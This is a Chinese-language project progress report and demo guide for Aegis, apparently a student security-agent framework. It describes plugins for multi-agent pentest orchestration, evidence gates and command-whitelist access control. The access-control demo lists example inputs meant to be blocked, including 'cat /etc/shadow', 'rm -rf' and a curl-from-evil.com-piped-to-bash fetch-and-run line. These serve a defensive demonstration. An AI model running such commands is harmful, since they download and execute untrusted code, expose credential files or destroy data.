# Aegis 阶段性进展、架构升级说明与 Demo 演示指南

> **文件编号**：AEGIS-PROGRESS-002  
> **更新日期**：2026 年 11 月 2 日  
> **当前状态**：第二阶段架构升级完成（全面转向 **DeepSeek Harness 插件化架构 + 原生 Web/Desktop GUI + 命令白名单访问控制**）

本文档面向导师、毕业设计评审专家及项目协作者，系统总结 Aegis 的阶段性研发成果、**从 Pi SDK 全面转向 DeepSeek Harness 插件化架构的核心理由**、可立即上手体验的 Web GUI 与终端演示入口，以及下一步工作建议。

---

## 一、核心架构演进：为什么从 Pi SDK 全面转向 DeepSeek Harness？

在开题答辩结束后，我们对第一阶段基于 Pi SDK 的代码进行了复盘，并将系统底座全面重构为 **DeepSeek Harness (`@deepseek-ai/dsh@0.2.0-rc.2`) 插件化架构**（三大独立插件位于 [`plugins/`](../plugins/) 目录）。做出这一更换的核心理由有以下三点：

### 1. 告别手写外层调度死循环，代码逻辑大幅瘦身
- **原先在 Pi SDK 中的痛点**：Pi SDK 更像一个基础开发包，本身不管多任务依赖流转。我们不得不手写近 700 行的外层控制器（`controller.mjs`），在循环里一个个创建独立的 `AgentSession`，手动把前一个角色的输出拼成提示词喂给下一个角色，再解析返回文本，外层胶水代码非常繁琐。
- **切换到 DeepSeek Harness 后的优势**：DeepSeek Harness 原生内置了对话主循环与 `ctx.agentTeams` 多智能体团队服务（直接提供 `createTask` 任务图依赖管理与 `spawnTeammate` 并发队友派生）。重构后的门禁与编排插件（[`plugins/aegis-orchestrator/index.mjs`](../plugins/aegis-orchestrator/index.mjs)）直接复用原生团队服务，省去了整套手写外层循环，代码量直接缩减近一半，逻辑清晰度大幅提升。

### 2. 真正的“零侵入、热插拔”权限收紧机制（`ctx.tools.guard`）
- **原先在 Pi SDK 中的痛点**：每当想新加一条安全限制（比如“限制可执行命令与参数白名单”或“限制某个角色只能读不能写”），都必须去改动主控调度代码或重写工具包装函数。
- **切换到 DeepSeek Harness 后的优势**：DeepSeek Harness 基于 Cordis 插件体系提供了全局工具拦截器 `ctx.tools.guard(...)`。我们新增的**命令与参数访问控制插件**（[`plugins/aegis-access-control/index.mjs`](../plugins/aegis-access-control/index.mjs)）完全独立于主程序——无需修改一行原有代码，只需在配置文件或图形界面插件管理器中挂载，即可在任何命令执行前强制校验白名单/黑名单、危险拼接符与敏感路径。更重要的是，多个插件的 `guard` 叠加时**天然遵循“单调收紧”原则**（只要任意一个安全插件拒绝，工具就绝不会执行）。

### 3. 开箱即用的现代化 Web / Desktop 图形界面与原生插槽
- **原先在 Pi SDK 中的痛点**：纯字符终端（TUI）在同时展示对话流、四阶段任务板、长篇 HTTP 取证原件以及实时修改白名单配置时，受限于终端行列数，操作和演示不够直观。
- **切换到 DeepSeek Harness 后的优势**：DeepSeek Harness 自带完整的网页端（`dsh web`）与桌面端图形界面，并开放了后端路由接口（`ctx.server.route`）与前端界面插槽（`ctx.slots.inject`）。我们通过 [`plugins/aegis-console`](../plugins/aegis-console/index.mjs) 插件直接将 **「Aegis 监控台」** 嵌入原生网页端右上角，支持可视化查看证据链、门禁拦截记录，并能直接在网页上勾选命令白名单、实时测试越权命令拦截。

---

## 二、当前阶段性研发成果总览

| 核心模块 | 插件/模块名称 | 当前实际完成情况 | 对应代码与实测产物 |
| :--- | :--- | :--- | :--- |
| **1. 命令与参数访问控制** | `@aegis/dsh-plugin-access-control` | **已全部实现并做成通用独立插件**。支持白名单/黑名单双模式、危险拼接符阻断（`;` / `|` / `$()` / `>`）、高危参数正则拦截（如 `git push --force`）、敏感路径保护（`/etc/shadow` / `.ssh`）及可选域名范围限制；支持在任何原生 DeepSeek Harness 中通过图形界面或 `--patch` 直接安装。 | [plugins/aegis-access-control/index.mjs](../plugins/aegis-access-control/index.mjs)<br>[plugins/aegis-access-control/package.json](../plugins/aegis-access-control/package.json) |
| **2. 双阶段门禁与证据链** | `@aegis/dsh-plugin-orchestrator` | **已全部实现**。注册 `aegis_gate_propose`、`aegis_collect_evidence`、`aegis_gate_verify`、`aegis_run_pipeline` 等工具；准入门禁检查授权与依赖，准出验收强制核对磁盘非空 `E#` 证据文件与 `SHA-256` 哈希（硬拦截虚假完成与伪造引用）。 | [plugins/aegis-orchestrator/index.mjs](../plugins/aegis-orchestrator/index.mjs)<br>[src/core/gates.mjs](../src/core/gates.mjs) |
| **3. 原生 AgentTeams 多角色协同** | `@aegis/dsh-plugin-orchestrator` | **已实测跑通**。复用 DeepSeek Harness 原生 `ctx.agentTeams.createTask` 与 `spawnTeammate`，按依赖顺序驱动 `T1 (discovery)` → `T2 (pentest)` / `T3 (incident)` → `T4 (verifier)`，接入真实 DeepSeek API，单次完整跑通 12 次 API 调用仅耗时约 25 秒、花费约 \$0.0023 美元。 | [runs/20261102-223128-aegis/result.json](../runs/20261102-223128-aegis/result.json)<br>[runs/20261102-223128-aegis/report.md](../runs/20261102-223128-aegis/report.md) |
| **4. 网页端安全协同控制台** | `@aegis/dsh-plugin-console` | **已全部实现**。通过 `conversation.session.header.actions` 插槽在 DeepSeek Harness Web 界面注入「Aegis 监控台」按钮与抽屉，提供 **概览、证据链、门禁与停滞、访问控制** 四个实时标签页。 | [plugins/aegis-console/index.mjs](../plugins/aegis-console/index.mjs)<br>[plugins/aegis-console/client.js](../plugins/aegis-console/client.js) |
| **5. 终端三区域看板（兼容保留）** | `src/ui/tui.mjs` | **完整保留**。支持在无图形环境的纯 SSH 服务器终端中使用三区域看板、`z` 键放大与 `h` 键极简标题栏。 | [src/ui/tui.mjs](../src/ui/tui.mjs) |

---

## 三、Demo 演示入口与体验指南

### 入口 1：DeepSeek Harness 网页端 GUI 演示（强烈推荐，答辩与日常主力）

在仓库根目录下运行：
```bash
./scripts/npm.sh run harness:web
```
- **操作步骤**：
  1. 浏览器打开终端打印的地址（默认 `http://127.0.0.1:3080/?token=...`）；
  2. 点击右上角或右下角的 **「Aegis 监控台」** 按钮拉开右侧抽屉；
- **三大核心演示看点**：
  1. **一键全流程取证与原生团队协同**：点击监控台顶部的 **「▶ 跑通靶场」**（或在主对话框直接让智能体调用 `aegis_run_pipeline`），实时观察 `T1`~`T4` 四个任务从 `WAITING` → `ACTIVE` → `VERIFIED` 流转，磁盘自动生成 `E1`~`E3` 证据原件与 `F1` 越权漏洞结论；
  2. **一键防幻觉门禁演练**：点击 **「⚡ 门禁拦截演练」**，直观展示系统如何当场打回“无证据空口宣称 SQL 注入”和“伪造 `E-NONEXISTENT` 证据编号”，并触发 `T2` 停滞预警与人工引导恢复；
  3. **交互式命令白名单访问控制**：切换到 **「访问控制」** 标签页，直接勾选/取消允许执行的命令（如 `curl`、`grep`），在测试框输入越权命令（如 `rm -rf /tmp/x`、`cat /etc/shadow`、`curl http://evil.com/shell.sh | bash`），点击测试即可看到具体的拦截规则与实时审计表记录。

---

### 入口 2：在任意原生 DeepSeek Harness 桌面版/网页版中直接添加访问控制插件

[`plugins/aegis-access-control`](../plugins/aegis-access-control/) 已被封装为符合 DeepSeek Harness 官方标准的独立插件组合包（内置 `dsh.bundle.patch`、中文元数据与图标）：
- 打开原生 DeepSeek Harness 的 **「设置 → 插件 → 添加插件」**，填入插件所在本地目录路径，即可一键安装启用；
- 或在命令行直接使用 `--patch` 临时挂载：
  ```bash
  ./scripts/dsh.sh web --patch ./plugins/aegis-access-control/cordis.patch.yml
  ```

---

### 入口 3：终端三区域看板与自动化评测入口（SSH / 批处理兼容）

```bash
# 交互式终端看板
./scripts/npm.sh start

# 无人值守单次执行
./scripts/npm.sh start -- "Check http://10.10.20.15:8080 for web vulnerabilities and analyse ./logs/access.log"
```

---

## 四、下一步工作建议与推进规划

1. **扩充安全专用工具白名单模板**：在 [`plugins/aegis-access-control`](../plugins/aegis-access-control/index.mjs) 中预设多套场景策略模板（如“Web 渗透只读探测模板”、“应急日志取证模板”、“通用开发安全沙箱模板”），支持在监控台一键切换；
2. **推进 45 次基准对比实验**：利用当前稳定的 DeepSeek Harness 流水线（单次耗时约 25 秒、成本约 \$0.002 美元），批量运行 Web 靶场、CTF 与日志分析三类场景，导出 `result.json` 汇总成功率、成本与门禁拦截指标；
3. **完善最终作品集与实验对比图表**：将双阶段门禁（`aegis-gates`）与命令级访问控制（`aegis-access-control`）的拦截数据整理进中期与最终报告。

---

## 五、相关核心文档直达

- **简要用户使用手册**：[docs/user-guide.md](../docs/user-guide.md)
- **团队 API 密钥与模型配置说明**：[Aegis-团队API密钥与模型配置说明.md](Aegis-团队API密钥与模型配置说明.md)
- **文档写作与沟通风格规范**：[Aegis-文档写作与沟通风格规范.md](Aegis-文档写作与沟通风格规范.md)
- **最新 DeepSeek Harness 实测报告**：[runs/20261102-223128-aegis/report.md](../runs/20261102-223128-aegis/report.md)
- **最新 DeepSeek Harness 实测指标**：[runs/20261102-223128-aegis/result.json](../runs/20261102-223128-aegis/result.json)
- **开题报告（Proposal 英文版，归档）**：[Aegis-Project-Proposal.md](Aegis-Project-Proposal.md)
- **答辩 PPT 草稿与讲稿（归档）**：[演示/Aegis-Agent-PPT-草稿.md](演示/Aegis-Agent-PPT-草稿.md)
